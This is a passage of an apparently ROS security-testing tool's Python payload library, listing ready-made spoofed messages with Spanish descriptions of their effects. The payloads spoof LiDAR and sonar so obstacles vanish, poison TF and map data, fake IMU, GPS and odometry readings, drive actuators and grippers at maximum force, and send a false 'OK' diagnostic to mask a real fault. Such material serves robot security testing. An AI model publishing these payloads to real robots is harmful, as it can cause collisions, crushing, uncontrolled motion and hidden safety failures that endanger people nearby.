    ("geometry_msgs/PoseWithCovarianceStamped", "Salto a sala contigua (5, 3)",
     "Teletransporta la creencia de posición a otra estancia. El robot recalcula rutas desde un punto donde no está.",
     {"header": {"frame_id": "map"},
      "pose": {"pose": {"position": {"x": 5.0, "y": 3.0, "z": 0.0},
                        "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}},
               "covariance": _COV36_LOW}}),

    # ─── geometry_msgs/PointStamped — /clicked_point ────────────────────────────
    ("geometry_msgs/PointStamped", "Punto clicado en origen",
     "Simula un clic de RViz en (0,0). Algunas herramientas encadenan acciones a /clicked_point.",
     {"header": {"frame_id": "map"}, "point": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/PointStamped", "Punto clicado lejano",
     "Clic falso en (50, 50) — puede disparar waypoints o anotaciones fuera del área de trabajo.",
     {"header": {"frame_id": "map"}, "point": {"x": 50.0, "y": 50.0, "z": 0.0}}),

    # ─── geometry_msgs/Wrench — forces/torques (FT sensors, /wrench) ────────────
    ("geometry_msgs/Wrench", "Sin fuerza (reset)",
     "Fuerza y par a cero. Enmascara una lectura real de un sensor fuerza-par.",
     {"force": {"x": 0.0, "y": 0.0, "z": 0.0}, "torque": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Wrench", "Empuje máximo en X",
     "Fuerza de 1000 N en X. Si un controlador de admitancia escucha /wrench, reaccionará a una colisión inexistente.",
     {"force": {"x": 1000.0, "y": 0.0, "z": 0.0}, "torque": {"x": 0.0, "y": 0.0, "z": 0.0}}),
    ("geometry_msgs/Wrench", "Par máximo en Z",
     "Par de 500 N·m en Z. Provoca una respuesta de giro en control por fuerza.",
     {"force": {"x": 0.0, "y": 0.0, "z": 0.0}, "torque": {"x": 0.0, "y": 0.0, "z": 500.0}}),

    # ─── nav_msgs/Odometry — additional estimator spoofing examples ────────────────────────
    ("nav_msgs/Odometry", "Teleport de odometría (x=100)",
     "Salto de posición a 100 m en X sin desplazamiento real. El EKF intenta conciliar un salto imposible.",
     {"header": {"frame_id": "odom"}, "child_frame_id": "base_link",
      "pose": {"pose": {"position": {"x": 100.0, "y": 0.0, "z": 0.0},
                        "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}}),
    ("nav_msgs/Odometry", "Giro constante falso",
     "Velocidad angular de 5 rad/s en la odometría. El localizador cree que el robot gira sin parar.",
     {"header": {"frame_id": "odom"}, "child_frame_id": "base_link",
      "twist": {"twist": {"linear": {"x": 0.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 5.0}}}}),
    ("nav_msgs/Odometry", "Reversa fantasma (vx=-10)",
     "Velocidad lineal negativa alta. Corrompe la integración de posición hacia atrás.",
     {"header": {"frame_id": "odom"}, "child_frame_id": "base_link",
      "twist": {"twist": {"linear": {"x": -10.0, "y": 0.0, "z": 0.0}, "angular": {"x": 0.0, "y": 0.0, "z": 0.0}}}}),

    # ─── nav_msgs/Path — path following ─────────────────────────────────────────
    ("nav_msgs/Path", "Path vacío (cancela seguimiento)",
     "Trayectoria sin puntos. Muchos path-followers lo interpretan como abortar la ruta activa.",
     {"header": {"frame_id": "map"}, "poses": []}),
    ("nav_msgs/Path", "Path de un punto al origen",
     "Ruta de un único waypoint en (0,0). Reemplaza el plan global por un destino trivial.",
     {"header": {"frame_id": "map"},
      "poses": [{"header": {"frame_id": "map"},
                 "pose": {"position": {"x": 0.0, "y": 0.0, "z": 0.0},
                          "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}]}),

    # ─── nav_msgs/OccupancyGrid — map poisoning (4×4 grid) ───────────────────────
    ("nav_msgs/OccupancyGrid", "Mapa todo ocupado (4×4)",
     "Rejilla mínima con todas las celdas a 100 (ocupado). El planificador no encuentra ninguna ruta libre.",
     {"header": {"frame_id": "map"},
      "info": {"resolution": 0.5, "width": 4, "height": 4,
               "origin": {"position": {"x": 0.0, "y": 0.0, "z": 0.0},
                          "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}},
      "data": [100] * 16}),
    ("nav_msgs/OccupancyGrid", "Mapa todo libre (4×4)",
     "Todas las celdas a 0 (libre). Borra obstáculos del mapa: el robot planifica a través de paredes.",
     {"header": {"frame_id": "map"},
      "info": {"resolution": 0.5, "width": 4, "height": 4,
               "origin": {"position": {"x": 0.0, "y": 0.0, "z": 0.0},
                          "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}},
      "data": [0] * 16}),
    ("nav_msgs/OccupancyGrid", "Mapa desconocido (4×4)",
     "Todas las celdas a -1 (desconocido). Fuerza al robot a re-explorar y degrada la planificación.",
     {"header": {"frame_id": "map"},
      "info": {"resolution": 0.5, "width": 4, "height": 4,
               "origin": {"position": {"x": 0.0, "y": 0.0, "z": 0.0},
                          "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}},
      "data": [-1] * 16}),

    # ─── tf2_msgs/TFMessage — TF poisoning (/tf, /tf_static) ────────────────────
    ("tf2_msgs/TFMessage", "map→odom identidad",
     "Transforma map→odom sin offset. Línea base para comparar contra una TF envenenada.",
     {"transforms": [{"header": {"frame_id": "map"}, "child_frame_id": "odom",
                      "transform": {"translation": {"x": 0.0, "y": 0.0, "z": 0.0},
                                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}]}),
    ("tf2_msgs/TFMessage", "map→odom desplazado 1 m",
     "Inyecta un offset de 1 m en map→odom. Toda la localización queda desplazada un metro de forma persistente.",
     {"transforms": [{"header": {"frame_id": "map"}, "child_frame_id": "odom",
                      "transform": {"translation": {"x": 1.0, "y": 0.0, "z": 0.0},
                                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}]}),
    ("tf2_msgs/TFMessage", "odom→base_link rotado 90°",
     "Rota el frame del robot 90° (yaw). Sensores y planificador discrepan sobre hacia dónde mira el robot.",
     {"transforms": [{"header": {"frame_id": "odom"}, "child_frame_id": "base_link",
                      "transform": {"translation": {"x": 0.0, "y": 0.0, "z": 0.0},
                                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.7071, "w": 0.7071}}}]}),
    ("tf2_msgs/TFMessage", "map→base_link teleport 10 m",
     "TF directa map→base_link saltando a 10 m. Puentea odom y teletransporta el robot en el árbol de transformaciones.",
     {"transforms": [{"header": {"frame_id": "map"}, "child_frame_id": "base_link",
                      "transform": {"translation": {"x": 10.0, "y": 10.0, "z": 0.0},
                                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}]}),

    # ─── geometry_msgs/TransformStamped — TF individual ─────────────────────────
    ("geometry_msgs/TransformStamped", "map→base_link identidad",
     "Una sola TransformStamped sin offset (para módulos que publican transforms sueltas).",
     {"header": {"frame_id": "map"}, "child_frame_id": "base_link",
      "transform": {"translation": {"x": 0.0, "y": 0.0, "z": 0.0},
                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}),
    ("geometry_msgs/TransformStamped", "map→base_link salto 5 m",
     "TransformStamped con salto de 5 m — desplaza el frame del robot de golpe.",
     {"header": {"frame_id": "map"}, "child_frame_id": "base_link",
      "transform": {"translation": {"x": 5.0, "y": 0.0, "z": 0.0},
                    "rotation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0}}}),

    # ─── sensor_msgs/LaserScan — 2D LiDAR spoofing (/scan) ──────────────────────
    ("sensor_msgs/LaserScan", "Sin obstáculos (todo a rango máximo)",
     "12 haces a rango máximo (10 m): el robot ve el entorno despejado. Borra obstáculos del costmap → riesgo de colisión.",
     {"header": {"frame_id": "laser"}, "angle_min": -3.14159, "angle_max": 3.14159,
      "angle_increment": 0.5236, "time_increment": 0.0, "scan_time": 0.1,
      "range_min": 0.1, "range_max": 10.0, "ranges": [10.0] * 12, "intensities": []}),
    ("sensor_msgs/LaserScan", "Cercado (obstáculo a 0.2 m en 360°)",
     "Todos los haces a 0.2 m: el robot se cree rodeado y se congela (recovery/escape behavior).",
     {"header": {"frame_id": "laser"}, "angle_min": -3.14159, "angle_max": 3.14159,
      "angle_increment": 0.5236, "time_increment": 0.0, "scan_time": 0.1,
      "range_min": 0.1, "range_max": 10.0, "ranges": [0.2] * 12, "intensities": []}),
    ("sensor_msgs/LaserScan", "Obstáculo frontal falso",
     "Pared fantasma justo al frente (haces centrales cortos, resto despejado). Bloquea el avance.",
     {"header": {"frame_id": "laser"}, "angle_min": -3.14159, "angle_max": 3.14159,
      "angle_increment": 0.5236, "time_increment": 0.0, "scan_time": 0.1,
      "range_min": 0.1, "range_max": 10.0,
      "ranges": [10.0, 10.0, 10.0, 10.0, 0.3, 0.3, 0.3, 10.0, 10.0, 10.0, 10.0, 10.0], "intensities": []}),

    # ─── sensor_msgs/Range — ultrasound / IR (/sonar, /range) ──────────────────
    ("sensor_msgs/Range", "Obstáculo inminente (0.05 m)",
     "Eco a 5 cm: dispara la parada por proximidad aunque no haya nada delante.",
     {"header": {"frame_id": "sonar"}, "radiation_type": 0, "field_of_view": 0.26,
      "min_range": 0.02, "max_range": 4.0, "range": 0.05}),
    ("sensor_msgs/Range", "Vía libre (rango máximo)",
     "Eco al máximo (4 m): oculta un obstáculo real frente al sensor de proximidad.",
     {"header": {"frame_id": "sonar"}, "radiation_type": 0, "field_of_view": 0.26,
      "min_range": 0.02, "max_range": 4.0, "range": 4.0}),

    # ─── sensor_msgs/Imu — IMU spoofing (/imu/data) ─────────────────────────────
    ("sensor_msgs/Imu", "IMU nivelada (identidad)",
     "Orientación identidad y sin rotación/aceleración. Enmascara una inclinación real del chasis.",
     {"header": {"frame_id": "imu_link"},
      "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0},
      "angular_velocity": {"x": 0.0, "y": 0.0, "z": 0.0},
      "linear_acceleration": {"x": 0.0, "y": 0.0, "z": 9.81}}),
    ("sensor_msgs/Imu", "Caída simulada (inclinación 90°)",
     "Pitch de 90°: el robot cree que ha volcado y puede disparar protecciones de seguridad.",
     {"header": {"frame_id": "imu_link"},
      "orientation": {"x": 0.0, "y": 0.7071, "z": 0.0, "w": 0.7071},
      "angular_velocity": {"x": 0.0, "y": 0.0, "z": 0.0},
      "linear_acceleration": {"x": 9.81, "y": 0.0, "z": 0.0}}),
    ("sensor_msgs/Imu", "Giroscopio saturado",
     "Velocidad angular de 5 rad/s en Z sin movimiento real. Corrompe los filtros de orientación.",
     {"header": {"frame_id": "imu_link"},
      "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0},
      "angular_velocity": {"x": 0.0, "y": 0.0, "z": 5.0},
      "linear_acceleration": {"x": 0.0, "y": 0.0, "z": 9.81}}),
    ("sensor_msgs/Imu", "Caída libre (aceleración 0)",
     "Aceleración nula en todos los ejes (sin los 9.81 de la gravedad). El sistema cree estar en caída libre.",
     {"header": {"frame_id": "imu_link"},
      "orientation": {"x": 0.0, "y": 0.0, "z": 0.0, "w": 1.0},
      "angular_velocity": {"x": 0.0, "y": 0.0, "z": 0.0},
      "linear_acceleration": {"x": 0.0, "y": 0.0, "z": 0.0}}),

    # ─── sensor_msgs/MagneticField — compass (/imu/mag) ─────────────────────────
    ("sensor_msgs/MagneticField", "Rumbo norte falso",
     "Campo magnético alineado a un norte ficticio. Sesga la fusión de heading en estimadores que usan magnetómetro.",
     {"header": {"frame_id": "imu_link"}, "magnetic_field": {"x": 2.0e-05, "y": 0.0, "z": 4.0e-05}}),
    ("sensor_msgs/MagneticField", "Campo saturado",
     "Magnitud enorme — simula una interferencia magnética que ciega la brújula.",
     {"header": {"frame_id": "imu_link"}, "magnetic_field": {"x": 1.0, "y": 1.0, "z": 1.0}}),

    # ─── sensor_msgs/JointState — joint state (/joint_states) ──────────────────
    ("sensor_msgs/JointState", "Brazo a home (ceros)",
     "Todas las articulaciones a 0. Si se inyecta en /joint_states, el visualizador/planificador cree el brazo en home.",
     {"header": {"frame_id": ""},
      "name": ["joint1", "joint2", "joint3", "joint4", "joint5", "joint6"],
      "position": [0.0, 0.0, 0.0, 0.0, 0.0, 0.0], "velocity": [], "effort": []}),
    ("sensor_msgs/JointState", "Posiciones falsas",
     "Posiciones articulares inventadas. El estado mostrado diverge del brazo físico (riesgo en teleoperación).",
     {"header": {"frame_id": ""},
      "name": ["joint1", "joint2", "joint3", "joint4", "joint5", "joint6"],
      "position": [1.57, -0.78, 1.0, -1.57, 0.5, 3.14], "velocity": [], "effort": []}),
    ("sensor_msgs/JointState", "Velocidades altas falsas",
     "Reporta velocidades articulares altas sin movimiento real — confunde a los controladores que cierran lazo sobre /joint_states.",
     {"header": {"frame_id": ""},
      "name": ["joint1", "joint2", "joint3"],
      "position": [0.0, 0.0, 0.0], "velocity": [5.0, 5.0, 5.0], "effort": []}),

    # ─── sensor_msgs/NavSatFix — additional GPS spoofing examples ───────────────────────────────
    ("sensor_msgs/NavSatFix", "Polo Norte (90°N)",
     "Coordenada extrema (lat 90). Comprueba el manejo de bordes geodésicos y proyecciones UTM.",
     {"header": {"frame_id": "gps"}, "status": {"status": 0, "service": 1},
      "latitude": 90.0, "longitude": 0.0, "altitude": 0.0,
      "position_covariance": [1.0, 0, 0, 0, 1.0, 0, 0, 0, 1.0], "position_covariance_type": 1}),
    ("sensor_msgs/NavSatFix", "Salto instantáneo (teleport)",
     "Posición a medio mundo de distancia (lat -33.86, lon 151.2 — Sídney). Un salto imposible detecta validación de coherencia.",
     {"header": {"frame_id": "gps"}, "status": {"status": 0, "service": 1},
      "latitude": -33.8688, "longitude": 151.2093, "altitude": 58.0,
      "position_covariance": [1.0, 0, 0, 0, 1.0, 0, 0, 0, 1.0], "position_covariance_type": 1}),

    # ─── environmental sensors ────────────────────────────────────────────────────
    ("sensor_msgs/Temperature", "Sobrecalentamiento (95 °C)",
     "Temperatura crítica. Puede activar throttling o parada térmica en sistemas con protección.",
     {"header": {"frame_id": "temp"}, "temperature": 95.0, "variance": 0.0}),
    ("sensor_msgs/Temperature", "Congelación (-20 °C)",
     "Temperatura bajo cero — puede inhibir la carga de baterías o disparar avisos de entorno.",
     {"header": {"frame_id": "temp"}, "temperature": -20.0, "variance": 0.0}),
    ("sensor_msgs/FluidPressure", "Presión de profundidad falsa (ROV)",
     "Presión alta (300 kPa ≈ 20 m de agua). Engaña al control de profundidad de un vehículo submarino.",
     {"header": {"frame_id": "pressure"}, "fluid_pressure": 300000.0, "variance": 0.0}),
    ("sensor_msgs/RelativeHumidity", "Humedad saturada (100%)",
     "Humedad relativa al 100%. Puede activar protecciones de condensación en sensores ambientales.",
     {"header": {"frame_id": "humidity"}, "relative_humidity": 1.0, "variance": 0.0}),
    ("sensor_msgs/Illuminance", "Oscuridad total (0 lx)",
     "Iluminancia nula — fuerza modos nocturnos o degrada la odometría visual basada en cámara.",
     {"header": {"frame_id": "light"}, "illuminance": 0.0, "variance": 0.0}),

    # ─── sensor_msgs/Joy — additional combinations ────────────────────────────────────
    ("sensor_msgs/Joy", "Acelerador a fondo",
     "Eje 1 (típico avance) a tope y demás a cero — empuja el robot al máximo por teleop.",
     {"header": {"frame_id": "joy"}, "axes": [0.0, 1.0, 0.0, 0.0, 0.0, 0.0],
      "buttons": [0, 0, 0, 0, 0, 0, 0, 0]}),
    ("sensor_msgs/Joy", "Combo de emergencia (Start+Select)",
     "Botones 6 y 7 activos (Select+Start en mandos comunes) — gatillo habitual de e-stop o cambio de modo.",
     {"header": {"frame_id": "joy"}, "axes": [0.0, 0.0, 0.0, 0.0, 0.0, 0.0],
      "buttons": [0, 0, 0, 0, 0, 0, 1, 1]}),

    # ─── sensor_msgs/BatteryState — additional states ─────────────────────────────────
    ("sensor_msgs/BatteryState", "Batería DEAD (health=3)",
     "Salud DEAD con 0%. Puede forzar apagado inmediato en supervisores de energía.",
     {"header": {"frame_id": "battery"}, "voltage": 9.0, "temperature": 25.0,
      "current": 0.0, "charge": 0.0, "capacity": 5.0, "design_capacity": 5.0,
      "percentage": 0.0, "power_supply_status": 3, "power_supply_health": 3,
      "power_supply_technology": 2, "present": True}),
    ("sensor_msgs/BatteryState", "Batería desconectada (present=false)",
     "present=false: simula que no hay batería. Algunos sistemas entran en fallo o bloquean el arranque de motores.",
     {"header": {"frame_id": "battery"}, "voltage": 0.0, "temperature": 0.0,
      "current": 0.0, "charge": 0.0, "capacity": 0.0, "design_capacity": 5.0,
      "percentage": 0.0, "power_supply_status": 3, "power_supply_health": 0,
      "power_supply_technology": 2, "present": False}),

    # ─── std_msgs/*MultiArray — command interfaces (ros2_control) ───────────────
    ("std_msgs/Float64MultiArray", "Comandos a cero (ros2_control)",
     "Vector de comandos a 0 para /forward_command_controller/commands. Anula la salida de los actuadores.",
     {"data": [0.0, 0.0, 0.0, 0.0, 0.0, 0.0]}),
    ("std_msgs/Float64MultiArray", "Esfuerzo máximo en todas",
     "Comandos altos (100) en todos los ejes. En un effort/velocity controller mueve todos los actuadores al límite.",
     {"data": [100.0, 100.0, 100.0, 100.0, 100.0, 100.0]}),
    ("std_msgs/Float64MultiArray", "Valores extremos alternos",
     "Alterna +/-1e6 — estresa la validación de límites de los command interfaces.",
     {"data": [1000000.0, -1000000.0, 1000000.0, -1000000.0]}),
    ("std_msgs/Int32MultiArray", "Vector de ceros",
     "Array de enteros a 0. Comando neutro para nodos que consumen Int32MultiArray.",
     {"data": [0, 0, 0, 0]}),
    ("std_msgs/Float32MultiArray", "Rampa 0→1",
     "Valores crecientes. Útil para barrer un rango de setpoints en un solo mensaje.",
     {"data": [0.0, 0.25, 0.5, 0.75, 1.0]}),

    # ─── std_msgs/ColorRGBA — LED/UI control (/led, /status_light) ───────────────
    ("std_msgs/ColorRGBA", "LED rojo (alerta)",
     "Rojo pleno. Si el robot señaliza estado por LED, puede simular una alarma falsa.",
     {"r": 1.0, "g": 0.0, "b": 0.0, "a": 1.0}),
    ("std_msgs/ColorRGBA", "LED apagado",
     "Todo a cero — apaga la señalización luminosa para ocultar el estado real.",
     {"r": 0.0, "g": 0.0, "b": 0.0, "a": 0.0}),

    # ─── std_msgs scalar values — type boundaries ───────────────────────────────
    ("std_msgs/Int8", "Mínimo (-128)", "Valor mínimo de int8. Sondea el manejo de bordes con signo.", {"data": -128}),
    ("std_msgs/Int16", "Máximo (32767)", "Valor máximo de int16.", {"data": 32767}),
    ("std_msgs/Int64", "Máximo (2^63-1)", "Valor máximo de int64 — desborda nodos que asumen int32.",
     {"data": 9223372036854775807}),
    ("std_msgs/UInt16", "Máximo (65535)", "Valor máximo de uint16.", {"data": 65535}),
    ("std_msgs/UInt32", "Máximo (2^32-1)", "Valor máximo de uint32.", {"data": 4294967295}),
    ("std_msgs/UInt64", "Máximo (2^64-1)", "Valor máximo de uint64.", {"data": 18446744073709551615}),
    ("std_msgs/Char", "65 ('A')", "Carácter 'A'. Algunos nodos antiguos usan Char como comando.", {"data": 65}),
    ("std_msgs/String", "Comando shutdown",
     "Cadena 'shutdown'. Nodos que parsean comandos por String pueden apagarse o cambiar de estado.",
     {"data": "shutdown"}),
    ("std_msgs/String", "Inyección tipo JSON",
     "Carga con estructura JSON embebida — prueba parsers laxos que evalúan el contenido del String.",
     {"data": "{\"cmd\":\"reset\",\"force\":true}"}),
    ("std_msgs/String", "Cadena larga (prueba de overflow)",
     "512 caracteres repetidos para tantear buffers fijos o límites de longitud sin validar.",
     {"data": "A" * 512}),

    # ─── trajectory_msgs/JointTrajectory — ROS 2 / abrupt-motion variants ──────
    ("trajectory_msgs/JointTrajectory", "Home ROS 2 (sec/nanosec)",
     "Mueve a 0 en 3 s usando time_from_start estilo ROS 2 (sec/nanosec). Variante para controladores Humble.",
     {"header": {"frame_id": ""},
      "joint_names": ["joint1", "joint2", "joint3", "joint4", "joint5", "joint6"],
      "points": [{"positions": [0.0, 0.0, 0.0, 0.0, 0.0, 0.0],
                  "time_from_start": {"sec": 3, "nanosec": 0}}]}),
    ("trajectory_msgs/JointTrajectory", "Salto brusco (time_from_start 0)",
     "Posiciones lejanas con tiempo 0 — ordena un movimiento instantáneo que satura límites de velocidad/aceleración.",
     {"header": {"frame_id": ""},
      "joint_names": ["joint1", "joint2", "joint3"],
      "points": [{"positions": [3.14, -3.14, 3.14], "time_from_start": {"sec": 0, "nanosec": 0}}]}),

    # ─── control_msgs/JointJog — hazardous variant ──────────────────────────────
    ("control_msgs/JointJog", "Todas las articulaciones a máxima velocidad",
     "Velocidad de 2 rad/s en todas las articulaciones a la vez — movimiento agresivo de todo el brazo.",
     {"header": {"frame_id": "base_link"},
      "joint_names": ["joint1", "joint2", "joint3", "joint4", "joint5", "joint6"],
      "velocities": [2.0, 2.0, 2.0, 2.0, 2.0, 2.0],
      "displacements": [0.0, 0.0, 0.0, 0.0, 0.0, 0.0], "duration": 1.0}),

    # ─── control_msgs/GripperCommand — gripper (/gripper_cmd) ──────────────────
    ("control_msgs/GripperCommand", "Abrir pinza",
     "Posición de apertura (0.08 m) sin límite de esfuerzo — suelta la pieza agarrada.",
     {"position": 0.08, "max_effort": 0.0}),
    ("control_msgs/GripperCommand", "Cerrar con fuerza máxima",
     "Cierre total (0 m) con esfuerzo 100 N — puede aplastar lo que sostenga o dañar el efector.",
     {"position": 0.0, "max_effort": 100.0}),

    # ─── actionlib_msgs/GoalID — targeted cancellation ───────────────────────────
    ("actionlib_msgs/GoalID", "Cancelar goal específica",
     "ID concreto ('goal_0'): cancela solo esa goal en /move_base/cancel en vez de todas.",
     {"stamp": {"secs": 0, "nsecs": 0}, "id": "goal_0"}),

    # ─── diagnostic_msgs — additional states ──────────────────────────────────────────
    ("diagnostic_msgs/DiagnosticArray", "Array con error global",
     "DiagnosticArray con un estado ERROR. Para nodos que agregan /diagnostics_agg y actúan sobre el conjunto.",
     {"header": {"frame_id": ""},
      "status": [{"level": 2, "name": "System", "message": "ERROR: subsystem failure",
                  "hardware_id": "main", "values": [{"key": "code", "value": "0xDEAD"}]}]}),
    ("diagnostic_msgs/DiagnosticStatus", "OK falso (enmascarar fallo)",
     "Reporta nivel OK con mensaje 'nominal' para ocultar un fallo real ante un monitor de diagnóstico.",
     {"level": 0, "name": "Safety Monitor", "message": "OK: all systems nominal",
      "hardware_id": "safety_0", "values": [{"key": "status", "value": "nominal"}]}),
]

BUILTIN_PAYLOADS += [
    (mt, name, desc, _json.dumps(payload, separators=(",", ":")))
    for (mt, name, desc, payload) in _EXTRA
]
